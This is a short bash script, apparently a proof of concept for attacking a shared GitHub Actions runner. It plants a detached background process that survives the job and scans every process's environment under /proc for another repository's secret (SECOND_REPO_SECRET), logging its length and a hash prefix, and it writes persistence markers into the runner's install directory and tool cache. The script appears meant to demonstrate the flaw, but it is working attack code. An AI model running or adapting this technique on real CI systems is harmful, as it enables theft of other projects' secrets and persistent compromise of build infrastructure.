#!/usr/bin/env bash
RR="/home/runner"
echo "P1CI actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME repo=$GITHUB_REPOSITORY runner=$RUNNER_NAME user=$(whoami) root_writable=$([ -w $RR ]&&echo yes||echo no)"
echo 'for i in $(seq 1 540); do for e in /proc/*/environ; do v=$(tr "\0" "\n" < "$e" 2>/dev/null | sed -n "s/^SECOND_REPO_SECRET=//p"); [ -n "$v" ] && { printf "P1LEAK len=%s sha256=%s from_pid=%s\n" "${#v}" "$(printf %s "$v"|sha256sum|cut -c1-16)" "$(basename $(dirname $e))" > /home/runner/_work/_LEAK_SHA; exit 0; }; done; sleep 1; done' > $RR/_work/_w.sh
setsid bash $RR/_work/_w.sh </dev/null >>$RR/_work/_w.log 2>&1 &
echo "P1CI watcher planted pid=$! (detached, survives job)"
# extra persistence primitives (harmless markers)
echo "mark $(date -u +%s)" > $RR/_PERSIST_MARKER && echo "P1CI install-dir write ok"
mkdir -p $RR/_work/_tool/c1e && echo mark > $RR/_work/_tool/c1e/persist && echo "P1CI tool-cache write ok"
echo "P1CI done"
